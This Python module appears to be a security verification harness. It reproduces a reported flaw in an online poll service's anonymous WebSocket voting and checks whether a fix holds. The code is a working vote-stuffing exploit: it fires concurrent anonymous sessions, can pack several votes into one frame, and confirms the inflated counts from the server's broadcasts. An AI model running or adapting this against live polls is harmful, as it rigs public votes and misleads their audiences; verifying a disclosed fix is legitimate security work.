"""Vote job runner and the quick A/B verification suite.

Each cast is one anonymous WebSocket connection with a fresh UUID, matching the
reported vulnerability.  The server's broadcast ``/fb/`` frames are used as the
source of truth for the observed delta; a sent frame alone is not called a
successful vote.
"""

from __future__ import annotations

import copy
import json
import random
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

import config
import monterosa
from state import ToolState
from utils import now_ts, safe_json


# ---------------------------------------------------------------------------
# Snapshot helpers
# ---------------------------------------------------------------------------


def target_votes(snapshot: dict | None, option_index: int) -> int:
    """Return the vote count for a 1-based option index from a snapshot."""
    votes = list((snapshot or {}).get("votes") or [])
    if 0 < option_index <= len(votes):
        return int(votes[option_index - 1])
    return 0


def feedback_snapshot(feedback: dict) -> dict:
    """Convert a parsed /fb/ frame into the observer snapshot shape."""
    votes = list(feedback.get("votes") or [])
    total = int(feedback.get("total") or sum(votes))
    return {
        "poll_id": int(feedback["poll_id"]),
        "votes": votes,
        "voters": int(feedback.get("voters") or total),
        "total": total,
        "revision": feedback.get("revision"),
        "source": feedback.get("source") or "regular",
        "updated_at": now_ts(),
    }


# ---------------------------------------------------------------------------
# Read-only count observer
# ---------------------------------------------------------------------------


class CountObserver(threading.Thread):
    """Keeps one subscription open and records feedback for one poll."""

    def __init__(
        self,
        store: ToolState,
        event_id: str,
        poll_id: int,
        user_agent: str | None = None,
    ) -> None:
        super().__init__(daemon=True, name=f"motm-observer-{poll_id}")
        self.store = store
        self.event_id = event_id
        self.poll_id = int(poll_id)
        self.user_agent = user_agent
        self.stop_event = threading.Event()
        self.ready = threading.Event()
        self.lock = threading.Lock()
        self.snapshot_data: dict | None = None
        self.last_error: str | None = None
        self._ws = None

    def stop(self) -> None:
        self.stop_event.set()
        ws = self._ws
        if ws is not None:
            try:
                ws.close()
            except Exception:  # noqa: BLE001
                pass

    def wait_ready(self, timeout: float = 20.0) -> bool:
        return self.ready.wait(timeout)

    def snapshot(self) -> dict | None:
        with self.lock:
            return copy.deepcopy(self.snapshot_data)

    def run(self) -> None:
        backoff = 1.0
        while not self.stop_event.is_set():
            try:
                with monterosa.connect_ws() as ws:
                    self._ws = ws
                    monterosa.subscribe(
                        ws, self.event_id, user_agent=self.user_agent
                    )
                    backoff = 1.0
                    while not self.stop_event.is_set():
                        try:
                            raw = ws.recv(timeout=5)
                        except TimeoutError:
                            continue
                        if isinstance(raw, bytes):
                            raw = raw.decode("utf-8", errors="replace")
                        raw = str(raw)
                        for part in monterosa.split_frames(raw):
                            create = monterosa.parse_create_frame(part)
                            if create and create.get("poll_id") == self.poll_id:
                                self.store.apply_create(self.event_id, create)
                            meta = monterosa.parse_poll_frame(part)
                            if meta and meta.get("poll_id") == self.poll_id:
                                self.store.apply_poll_meta(self.event_id, meta)
                            feedback = monterosa.parse_feedback_frame(part)
                            if (
                                feedback
                                and feedback.get("poll_id") == self.poll_id
                            ):
                                snap = feedback_snapshot(feedback)
                                with self.lock:
                                    self.snapshot_data = snap
                                self.ready.set()
                                self.store.apply_feedback(
                                    self.event_id, feedback
                                )
            except Exception as exc:  # noqa: BLE001 - reconnect loop
                if self.stop_event.is_set():
                    break
                self.last_error = f"{type(exc).__name__}: {exc}"
                self.stop_event.wait(backoff)
                backoff = min(backoff * 2, 15.0)
            finally:
                self._ws = None

    def wait_stable(
        self, quiet_seconds: float = 1.0, timeout: float = 5.0
    ) -> dict | None:
        """Settle on the current snapshot.

        This is a baseline helper only: it can return after ``quiet_seconds``
        even when no new frame arrived.  After sending a vote, use
        ``wait_for_target`` instead.
        """
        deadline = time.monotonic() + timeout
        last = self.snapshot()
        last_change = time.monotonic()
        while time.monotonic() < deadline:
            time.sleep(0.2)
            current = self.snapshot()
            if current != last:
                last = current
                last_change = time.monotonic()
            elif current is not None and (
                time.monotonic() - last_change >= quiet_seconds
            ):
                break
        return self.snapshot()

    def wait_for_target(
        self,
        option_index: int,
        timeout: float,
        stop_event: threading.Event | None = None,
    ) -> tuple[dict | None, bool]:
        """Wait until this option's count changes, or until ``timeout``.

        Unlike ``wait_stable``, this treats the initial snapshot as a
        baseline and does not return just because that baseline is stable.
        The server aggregates /fb/ pushes every ~10-15s, so a post-vote wait
        must be measured from the vote, not from the last received frame.
        """
        initial = self.snapshot()
        initial_target = target_votes(initial, option_index)
        deadline = time.monotonic() + max(0.0, timeout)
        while time.monotonic() < deadline:
            if stop_event is not None and stop_event.is_set():
                break
            time.sleep(0.2)
            current = self.snapshot()
            if target_votes(current, option_index) != initial_target:
                return current, True
        return self.snapshot(), False


# ---------------------------------------------------------------------------
# Rate limiting / attempts
# ---------------------------------------------------------------------------


class Pacer:
    """Spaces attempt starts across worker threads."""

    def __init__(self, interval_ms: int) -> None:
        self.interval = max(0.0, interval_ms / 1000.0)
        self.lock = threading.Lock()
        self.next_at = 0.0

    def wait(self, stop_event: threading.Event) -> bool:
        if self.interval <= 0:
            return not stop_event.is_set()
        with self.lock:
            now = time.monotonic()
            target = max(now, self.next_at)
            self.next_at = target + self.interval
        delay = target - time.monotonic()
        if delay > 0:
            return not stop_event.wait(delay)
        return not stop_event.is_set()


def _vote_attempt(
    attempt_index: int,
    job: "VoteJob",
    pacer: Pacer,
    stop_event: threading.Event,
) -> dict:
    record: dict[str, Any] = {
        "attempt": attempt_index,
        "started_at": now_ts(),
        "session_id": str(uuid.uuid4()),
        "status": "pending",
        "auth_ok": False,
        "subscribed": False,
        "feedback_before": None,
        "feedback_after": None,
        "vote_frame_sent": False,
        "error": None,
        "elapsed": None,
    }
    if stop_event.is_set():
        record["status"] = "stopped"
        return record
    if not pacer.wait(stop_event):
        record["status"] = "stopped"
        return record

    started = time.monotonic()
    frames: list[str] = []
    try:
        with monterosa.connect_ws() as ws:
            ws.send(monterosa.build_auth_frame(record["session_id"], job.user_agent))
            if not monterosa.wait_for_auth(ws, config.WS_AUTH_TIMEOUT):
                record["status"] = "no_auth"
                record["error"] = "authok timeout"
                return record
            record["auth_ok"] = True
            for frame in monterosa.build_subscribe_frames(
                job.poll["event_id"], config.PROJECT_ID
            ):
                ws.send(frame)
            record["subscribed"] = True

            feedback = monterosa.wait_for_feedback(
                ws,
                job.poll["poll_id"],
                timeout=config.WS_SUBSCRIBE_TIMEOUT,
                collect=frames,
            )
            if not feedback:
                record["status"] = "no_feedback"
                record["error"] = "target poll feedback timeout"
                return record
            record["feedback_before"] = {
                "votes": feedback.get("votes"),
                "total": feedback.get("total"),
                "revision": feedback.get("revision"),
            }

            vote_frame = monterosa.send_vote(
                ws,
                job.poll["event_id"],
                job.poll["poll_id"],
                job.option_index,
                job.count_per_frame,
            )
            record["vote_frame_sent"] = True
            record["status"] = "sent"
            record["vote_frame"] = vote_frame

            # Wait for the server's broadcast if it arrives; the job's own
            # observer is the authoritative counter, this is extra evidence.
            after = monterosa.wait_for_feedback(
                ws,
                job.poll["poll_id"],
                timeout=job.post_vote_wait_seconds,
                collect=frames,
            )
            if after:
                record["feedback_after"] = {
                    "votes": after.get("votes"),
                    "total": after.get("total"),
                    "revision": after.get("revision"),
                }
            record["frames_tail"] = [
                frame[:500] for frame in frames[-4:]
            ]
    except Exception as exc:  # noqa: BLE001 - one attempt failure
        # Once the vote frame is on the wire, a server-side close is not a
        # client failure.  The server may close to reject or simply after
        # accepting; only the observer's /fb/ delta can decide.  Counting this
        # as sent is essential when verifying a fix that closes the socket.
        if record.get("vote_frame_sent"):
            record["status"] = "sent"
            record["post_send_error"] = f"{type(exc).__name__}: {exc}"
            close_frame = getattr(exc, "rcvd", None)
            close_code = getattr(close_frame, "code", None)
            close_reason = getattr(close_frame, "reason", None)
            if close_code is not None:
                record["close_code"] = close_code
            if close_reason:
                record["close_reason"] = str(close_reason)
        else:
            record["status"] = "error"
            record["error"] = f"{type(exc).__name__}: {exc}"
    finally:
        record["elapsed"] = round(time.monotonic() - started, 2)
    return record


# ---------------------------------------------------------------------------
# Job
# ---------------------------------------------------------------------------


class VoteJob:
    def __init__(
        self,
        store: ToolState,
        poll: dict,
        mode: str = "reproduce",
        votes: int = config.DEFAULT_REPRODUCE_VOTES,
        verify_batch: int = config.DEFAULT_VERIFY_BATCH,
        option_index: int = 1,
        concurrency: int = config.DEFAULT_CONCURRENCY,
        delay_ms: int = config.DEFAULT_DELAY_MS,
        post_vote_wait_ms: int = config.DEFAULT_POST_VOTE_WAIT_MS,
        count_per_frame: int = 1,
        user_agent: str | None = None,
        operator_note: str = "",
    ) -> None:
        self.store = store
        self.poll = copy.deepcopy(poll)
        self.poll.pop("raw_frames", None)
        self.mode = mode  # reproduce | verify
        self.requested_votes = max(
            1, min(int(votes), config.MAX_VOTES_HARD)
        )
        self.verify_batch = max(
            1, min(int(verify_batch), config.MAX_VOTES_HARD)
        )
        self.option_index = int(option_index)
        self.concurrency = max(1, min(int(concurrency), config.MAX_CONCURRENCY))
        self.delay_ms = max(config.MIN_DELAY_MS, int(delay_ms))
        self.post_vote_wait_seconds = max(
            0.2, int(post_vote_wait_ms) / 1000.0
        )
        self.count_per_frame = max(1, int(count_per_frame))
        self.user_agent = user_agent
        self.operator_note = operator_note
        self.frame_format = config.VOTE_FRAME_FORMAT
        self.vulnerable_baseline = self.store.get_vulnerable_baseline(
            self.poll["event_id"], self.poll["poll_id"]
        )

        self.lock = threading.RLock()
        self.stop_event = threading.Event()
        self.status = "idle"
        self.phase = "Chưa chạy"
        self.started_at: int | None = None
        self.finished_at: int | None = None
        self.attempt_target = 0
        self.attempted = 0
        self.sent = 0
        self.error_count = 0
        self.stopped_count = 0
        self.attempts: list[dict] = []
        self.baseline: dict | None = None
        self.final: dict | None = None
        self.steps: list[dict] = []
        self.verdict = None
        self.verdict_detail = ""
        self.error: str | None = None
        self.observer: CountObserver | None = None
        self.log_path = self._make_log_path()
        self._log_lock = threading.Lock()

    # ------------------------------------------------------------------
    # Lifecycle
    # ------------------------------------------------------------------

    def start(self) -> None:
        with self.lock:
            if self.status in ("running",):
                return
            self.status = "running"
            self.phase = "Đang kết nối observer"
            self.started_at = now_ts()
        self._log(
            {
                "type": "job_start",
                "started_at": now_ts(),
                "mode": self.mode,
                "poll": self.poll,
                "option_index": self.option_index,
                "frame_format": self.frame_format,
                "vulnerable_baseline": self.vulnerable_baseline,
                "requested_votes": self.requested_votes,
                "verify_batch": self.verify_batch,
                "concurrency": self.concurrency,
                "delay_ms": self.delay_ms,
                "post_vote_wait_ms": int(self.post_vote_wait_seconds * 1000),
                "count_per_frame": self.count_per_frame,
                "operator_note": self.operator_note,
            }
        )
        thread = threading.Thread(
            target=self._run, daemon=True, name=f"motm-job-{self.poll['poll_id']}"
        )
        thread.start()

    def stop(self) -> None:
        self.stop_event.set()
        if self.observer:
            self.observer.stop()
        with self.lock:
            if self.status == "running":
                self.phase = "Đang dừng…"

    def is_running(self) -> bool:
        with self.lock:
            return self.status == "running"

    # ------------------------------------------------------------------
    # Execution
    # ------------------------------------------------------------------

    def _run(self) -> None:
        observer = CountObserver(
            self.store,
            self.poll["event_id"],
            int(self.poll["poll_id"]),
            self.user_agent,
        )
        self.observer = observer
        observer.start()
        try:
            if not observer.wait_ready(20.0):
                raise RuntimeError(
                    "Không nhận được bảng vote live từ server sau 20s"
                )
            baseline = observer.wait_stable(quiet_seconds=1.0, timeout=5.0)
            if baseline is None:
                raise RuntimeError("Không có baseline vote live")
            with self.lock:
                self.baseline = copy.deepcopy(baseline)

            if self.mode == "verify":
                self._run_verify(observer)
            else:
                self._run_reproduce(observer)
        except Exception as exc:  # noqa: BLE001
            with self.lock:
                self.status = "error"
                self.error = f"{type(exc).__name__}: {exc}"
                self.phase = "Lỗi"
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = self.error
            self._log(
                {"type": "job_error", "error": self.error, "at": now_ts()}
            )
        finally:
            observer.stop()
            with self.lock:
                if self.finished_at is None:
                    self.finished_at = now_ts()
                if self.status == "running":
                    self.status = "stopped"
                    self.phase = "Đã dừng"
                    if self.verdict is None:
                        self.verdict = "INCONCLUSIVE"
                        self.verdict_detail = "Job bị dừng trước khi hoàn tất"
            self._log(self.snapshot(include_attempts=False))
            try:
                observer.join(timeout=3)
            except Exception:  # noqa: BLE001
                pass

    def _run_reproduce(self, observer: CountObserver) -> None:
        with self.lock:
            self.phase = f"Đang bơm {self.requested_votes} vote"
            self.attempt_target = self.requested_votes
        baseline = self.baseline or observer.snapshot()
        self._log(
            {
                "type": "step_start",
                "step": "reproduce",
                "baseline": baseline,
                "requested": self.requested_votes,
            }
        )
        before = self._stats_marker()
        self._run_attempts(self.requested_votes, observer)
        final, target_changed, final_source, fresh_ok = (
            self._wait_final_snapshot(observer, baseline)
        )
        self._finish_step(
            "reproduce",
            baseline,
            final,
            self._stats_since(before),
            target_changed=target_changed,
            final_source=final_source,
            fresh_ok=fresh_ok,
        )
        self._decide_reproduce(
            baseline,
            final,
            fresh_ok=fresh_ok,
        )
        with self.lock:
            self.final = copy.deepcopy(final)
            self.status = "stopped" if self.stop_event.is_set() else "done"
            self.phase = "Hoàn tất"

    def _run_verify(self, observer: CountObserver) -> None:
        with self.lock:
            self.attempt_target = 1 + self.verify_batch
            self.phase = "Bước A — 1 vote mới"

        baseline_a = observer.wait_stable(quiet_seconds=1.0, timeout=5.0)
        self._log(
            {
                "type": "step_start",
                "step": "A",
                "baseline": baseline_a,
                "requested": 1,
            }
        )
        before_a = self._stats_marker()
        self._run_attempts(1, observer, label="A")
        final_a, changed_a, source_a, fresh_ok_a = (
            self._wait_final_snapshot(observer, baseline_a)
        )
        step_a = self._finish_step(
            "A — 1 vote mới",
            baseline_a,
            final_a,
            self._stats_since(before_a),
            target_changed=changed_a,
            final_source=source_a,
            fresh_ok=fresh_ok_a,
        )

        with self.lock:
            self.phase = f"Bước B — batch {self.verify_batch} vote"
        baseline_b = observer.wait_stable(quiet_seconds=1.0, timeout=5.0)
        self._log(
            {
                "type": "step_start",
                "step": "B",
                "baseline": baseline_b,
                "requested": self.verify_batch,
            }
        )
        before_b = self._stats_marker()
        self._run_attempts(self.verify_batch, observer, label="B")
        final_b, changed_b, source_b, fresh_ok_b = (
            self._wait_final_snapshot(observer, baseline_b)
        )
        step_b = self._finish_step(
            f"B — batch {self.verify_batch} vote",
            baseline_b,
            final_b,
            self._stats_since(before_b),
            target_changed=changed_b,
            final_source=source_b,
            fresh_ok=fresh_ok_b,
        )

        self._decide_verify(step_a, step_b)
        with self.lock:
            self.final = copy.deepcopy(final_b)
            self.status = "stopped" if self.stop_event.is_set() else "done"
            self.phase = "Hoàn tất"

    def _wait_final_snapshot(
        self, observer: CountObserver, baseline: dict | None
    ) -> tuple[dict | None, bool, str, bool]:
        """Wait for the aggregated /fb/ update, then take a fresh read.

        Returns ``(final_snapshot, target_changed, source, fresh_ok)``.
        ``source`` is ``"observer"``, ``"fresh"`` or ``"none"``.  A failed
        fresh subscription makes a negative verdict inconclusive.
        """
        base_target = target_votes(baseline, self.option_index)
        observed = observer.snapshot()
        if target_votes(observed, self.option_index) != base_target:
            observed_change = True
        else:
            observed, observed_change = observer.wait_for_target(
                self.option_index,
                config.VOTE_FEEDBACK_TIMEOUT,
                self.stop_event,
            )

        fresh = None
        fresh_ok = False
        if not self.stop_event.is_set():
            try:
                feedback = monterosa.fetch_feedback(
                    self.poll["event_id"],
                    self.poll["poll_id"],
                    timeout=config.WS_SUBSCRIBE_TIMEOUT,
                    user_agent=self.user_agent,
                )
                if feedback:
                    fresh = feedback_snapshot(feedback)
                    fresh_ok = True
            except Exception as exc:  # noqa: BLE001 - reported, not fatal
                self._log(
                    {
                        "type": "fresh_snapshot_error",
                        "error": f"{type(exc).__name__}: {exc}",
                        "at": now_ts(),
                    }
                )

        observed_target = target_votes(observed, self.option_index)
        fresh_target = target_votes(fresh, self.option_index)
        if fresh is not None and fresh_target >= observed_target:
            final = fresh
            source = "fresh"
        else:
            final = observed
            source = "observer" if observed is not None else "none"

        if final is None:
            return None, False, "none", fresh_ok

        changed = target_votes(final, self.option_index) != base_target
        # A fresh subscription should be current; if it raced ahead of the
        # observer and returned an older count, keep the higher observer read.
        if observed_change and observed_target > fresh_target:
            final = observed
            source = "observer"
            changed = True
        return final, changed, source, fresh_ok

    # ------------------------------------------------------------------
    # Batch helpers
    # ------------------------------------------------------------------

    def _run_attempts(
        self,
        count: int,
        observer: CountObserver,
        label: str | None = None,
    ) -> list[dict]:
        if count <= 0:
            return []
        pacer = Pacer(self.delay_ms)
        records: list[dict] = []
        start_offset = self.attempted
        with ThreadPoolExecutor(
            max_workers=max(1, min(self.concurrency, count))
        ) as pool:
            futures = [
                pool.submit(
                    self._worker_attempt,
                    start_offset + index + 1,
                    pacer,
                )
                for index in range(count)
            ]
            for future in futures:
                try:
                    record = future.result()
                except Exception as exc:  # noqa: BLE001
                    record = {
                        "attempt": -1,
                        "status": "error",
                        "error": f"{type(exc).__name__}: {exc}",
                    }
                records.append(record)
        # Progress is updated by the worker; keep a final stable snapshot.
        with self.lock:
            self.phase = (
                f"Hoàn tất {label}" if label else "Hoàn tất batch"
            )
        return records

    def _worker_attempt(self, index: int, pacer: Pacer) -> dict:
        with self.lock:
            self.attempted += 1
        record = _vote_attempt(index, self, pacer, self.stop_event)
        with self.lock:
            if record.get("status") == "sent":
                self.sent += 1
            elif record.get("status") == "stopped":
                self.stopped_count += 1
            else:
                self.error_count += 1
            self.attempts.append(record)
            self.phase = (
                f"Đã gửi {self.sent}/{self.attempt_target} — "
                f"lỗi {self.error_count}"
            )
        self._log({"type": "attempt", **record})
        return record

    def _stats_marker(self) -> tuple[int, int, int, int]:
        with self.lock:
            attempted = self.attempted
            sent = self.sent
            errors = self.error_count
        return (
            attempted,
            sent,
            errors,
            self._post_send_closed_count(),
        )

    def _stats_since(self, before: tuple[int, int, int, int]) -> dict:
        with self.lock:
            attempted = self.attempted - before[0]
            sent = self.sent - before[1]
            errors = self.error_count - before[2]
        closed = self._post_send_closed_count() - before[3]
        return {
            "attempted": attempted,
            "sent": sent,
            "errors": errors,
            "closed": max(0, closed),
        }

    def _finish_step(
        self,
        name: str,
        baseline: dict | None,
        final: dict | None,
        stats: dict | None = None,
        **extra,
    ) -> dict:
        delta = self._delta(baseline, final)
        stats = stats or {
            "attempted": self.attempted,
            "sent": self.sent,
            "errors": self.error_count,
            "closed": self._post_send_closed_count(),
        }
        step = {
            "name": name,
            "baseline": baseline,
            "final": final,
            "delta": delta,
            "attempted": stats.get("attempted", 0),
            "sent": stats.get("sent", 0),
            "errors": stats.get("errors", 0),
            "closed": stats.get("closed", 0),
        }
        step.update(extra)
        with self.lock:
            self.steps.append(step)
        self._log({"type": "step_result", **step})
        return step

    def _delta(self, baseline: dict | None, final: dict | None) -> dict:
        if not baseline or not final:
            return {
                "target": None,
                "total": None,
                "other": None,
                "target_percentage": None,
            }
        base_votes = list(baseline.get("votes") or [])
        final_votes = list(final.get("votes") or [])
        option_offset = self.option_index - 1
        length = max(len(base_votes), len(final_votes), self.option_index)
        base_votes += [0] * (length - len(base_votes))
        final_votes += [0] * (length - len(final_votes))
        target = final_votes[option_offset] - base_votes[option_offset]
        total = int(final.get("total") or 0) - int(
            baseline.get("total") or 0
        )
        return {
            "target": target,
            "total": total,
            "other": total - target,
            "target_votes": final_votes[option_offset],
            "baseline_target": base_votes[option_offset],
            "total_votes": int(final.get("total") or 0),
            "baseline_total": int(baseline.get("total") or 0),
        }

    def _post_send_closed_count(self) -> int:
        with self.lock:
            return sum(
                1 for item in self.attempts if item.get("post_send_error")
            )

    def _decide_reproduce(
        self,
        baseline: dict | None,
        final: dict | None,
        fresh_ok: bool,
    ) -> None:
        delta = self._delta(baseline, final)
        target = delta.get("target")
        expected = self.requested_votes
        with self.lock:
            sent = self.sent
            closed = self._post_send_closed_count()
            accepted = max(0, sent - closed)
            if target is None:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    "Thiếu baseline/final từ observer hoặc fresh snapshot."
                )
            elif target > 0 and accepted == 0:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    f"Option {self.option_index} tăng {target} vote nhưng "
                    "không có attempt nào được server chấp nhận; có thể là "
                    "vote organic hoặc frame bị reject. Không ghi baseline."
                )
            elif target > 0:
                effective = max(1, accepted)
                if target >= min(expected, effective):
                    self.verdict = "VULNERABLE"
                else:
                    self.verdict = "VULNERABLE (một phần)"
                self.verdict_detail = (
                    f"Option {self.option_index} tăng {target} vote sau "
                    f"{sent}/{expected} attempt đã gửi. Tổng poll tăng "
                    f"{delta.get('total')}."
                )
                self.vulnerable_baseline = (
                    self.store.record_vulnerable_baseline(
                        event_id=self.poll["event_id"],
                        poll_id=self.poll["poll_id"],
                        option_index=self.option_index,
                        frame_format=self.frame_format,
                        detail=self.verdict_detail,
                    )
                )
            elif sent > 0 and closed >= sent:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    f"Toàn bộ {closed}/{sent} connection bị server đóng "
                    "ngay sau frame vote; frame có thể bị reject hoặc "
                    "anonymous path bị chặn. Không thể kết luận."
                )
            elif not fresh_ok:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    "Không lấy được fresh /fb/ sau khi vote; không đủ "
                    "bằng chứng để kết luận BLOCKED."
                )
            elif delta.get("other"):
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    f"Option mục tiêu không tăng nhưng option khác tăng "
                    f"{delta.get('other')} vote. Có thể sai index/element "
                    f"hoặc có vote organic."
                )
            elif accepted >= expected and self.error_count == 0:
                self.verdict = "BLOCKED"
                self.verdict_detail = (
                    f"Không quan sát thấy vote nào được cộng sau {sent} "
                    f"attempt đã gửi (đã chờ phản hồi "
                    f"{int(config.VOTE_FEEDBACK_TIMEOUT)}s + fresh snapshot)."
                )
            else:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    f"Chưa đủ bằng chứng: gửi {sent}/{expected}, "
                    f"accepted {accepted}, lỗi {self.error_count}, "
                    f"delta option {target}."
                )
            if closed and "bị server đóng" not in self.verdict_detail:
                self.verdict_detail += (
                    f" {closed} connection bị server đóng ngay sau khi gửi "
                    "frame vote."
                )

    def _decide_verify(self, step_a: dict, step_b: dict) -> None:
        delta_a = step_a.get("delta") or {}
        delta_b = step_b.get("delta") or {}
        target_a = delta_a.get("target")
        target_b = delta_b.get("target")
        other_a = delta_a.get("other") or 0
        other_b = delta_b.get("other") or 0
        expected_a = 1
        expected_b = self.verify_batch
        sent_a = int(step_a.get("sent") or 0)
        sent_b = int(step_b.get("sent") or 0)
        closed_a = int(step_a.get("closed") or 0)
        closed_b = int(step_b.get("closed") or 0)
        errors = int(step_a.get("errors") or 0) + int(
            step_b.get("errors") or 0
        )
        sent = sent_a + sent_b
        expected = expected_a + expected_b
        with self.lock:
            if target_a is None or target_b is None:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    "Thiếu baseline/final từ observer hoặc fresh snapshot."
                )
            elif target_a > 0 or target_b > 0:
                accepted = max(1, sent - closed_a - closed_b)
                if target_a + target_b >= min(expected, accepted):
                    self.verdict = "STILL VULNERABLE"
                else:
                    self.verdict = "PARTIAL"
                self.verdict_detail = (
                    f"A tăng {target_a} vote (kỳ vọng 0 sau fix), "
                    f"B tăng {target_b} vote (kỳ vọng 0 sau fix)."
                )
            elif not (step_a.get("fresh_ok") and step_b.get("fresh_ok")):
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    "Không lấy được fresh /fb/ cho cả A và B; không đủ "
                    "bằng chứng để kết luận FIXED."
                )
            elif other_a or other_b:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    "Option mục tiêu không tăng nhưng option khác tăng "
                    f"(A {other_a}, B {other_b}). Kiểm tra lại index/element "
                    "hoặc loại trừ vote organic."
                )
            elif (
                sent_a >= expected_a
                and sent_b >= expected_b
                and errors == 0
            ):
                baseline = self.store.get_vulnerable_baseline(
                    self.poll["event_id"], self.poll["poll_id"]
                )
                same_option = (
                    baseline is not None
                    and int(baseline.get("option_index") or 0)
                    == self.option_index
                )
                same_format = (
                    baseline is not None
                    and baseline.get("frame_format") == self.frame_format
                )
                if not baseline or not same_option or not same_format:
                    self.verdict = "INCONCLUSIVE"
                    self.verdict_detail = (
                        "0 delta ở A và B nhưng chưa có baseline vulnerable "
                        "cùng poll/option/frame format. Chạy 'Tái hiện' "
                        "trước khi kết luận FIXED."
                    )
                else:
                    self.vulnerable_baseline = baseline
                    if closed_a or closed_b:
                        self.verdict = "FIXED"
                        self.verdict_detail = (
                            f"0 delta sau A+B; {closed_a + closed_b} "
                            "connection bị server đóng sau vote (anonymous "
                            "path bị chặn)."
                        )
                    else:
                        self.verdict = "FIXED"
                        self.verdict_detail = (
                            f"Đã gửi {sent} vote mới nhưng option mục tiêu "
                            f"không tăng ở cả bước A và B."
                        )
            else:
                self.verdict = "INCONCLUSIVE"
                self.verdict_detail = (
                    f"Chưa thể kết luận: gửi A {sent_a}/{expected_a}, "
                    f"B {sent_b}/{expected_b}, lỗi {errors}."
                )
            closed_after_send = self._post_send_closed_count()
            if (
                closed_after_send
                and self.verdict
                in ("PARTIAL", "STILL VULNERABLE", "INCONCLUSIVE", "FIXED")
                and "bị server đóng" not in self.verdict_detail
            ):
                self.verdict_detail += (
                    f" {closed_after_send} connection bị server đóng ngay "
                    "sau khi gửi frame vote."
                )

    # ------------------------------------------------------------------
    # Snapshot / logging
    # ------------------------------------------------------------------

    def snapshot(self, include_attempts: bool = True) -> dict:
        with self.lock:
            data = {
                "mode": self.mode,
                "status": self.status,
                "phase": self.phase,
                "started_at": self.started_at,
                "finished_at": self.finished_at,
                "attempt_target": self.attempt_target,
                "attempted": self.attempted,
                "sent": self.sent,
                "error_count": self.error_count,
                "stopped_count": self.stopped_count,
                "post_send_closed": sum(
                    1 for item in self.attempts if item.get("post_send_error")
                ),
                "baseline": copy.deepcopy(self.baseline),
                "final": copy.deepcopy(self.final),
                "steps": copy.deepcopy(self.steps),
                "verdict": self.verdict,
                "verdict_detail": self.verdict_detail,
                "error": self.error,
                "poll": copy.deepcopy(self.poll),
                "option_index": self.option_index,
                "frame_format": self.frame_format,
                "vulnerable_baseline": copy.deepcopy(
                    self.vulnerable_baseline
                ),
                "requested_votes": self.requested_votes,
                "verify_batch": self.verify_batch,
                "concurrency": self.concurrency,
                "delay_ms": self.delay_ms,
                "count_per_frame": self.count_per_frame,
                "log_path": str(self.log_path),
            }
            if include_attempts:
                data["attempts"] = copy.deepcopy(self.attempts[-80:])
            return data

    def _make_log_path(self) -> Path:
        stamp = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
        event_id = str(self.poll.get("event_id") or "event")[:8]
        poll_id = self.poll.get("poll_id") or "poll"
        return config.LOG_DIR / f"{stamp}-{event_id}-{poll_id}.jsonl"

    def _log(self, payload: dict) -> None:
        try:
            line = safe_json(payload)
            with self._log_lock:
                with self.log_path.open("a", encoding="utf-8") as handle:
                    handle.write(line + "\n")
        except Exception:  # noqa: BLE001 - logging must not kill the job
            pass
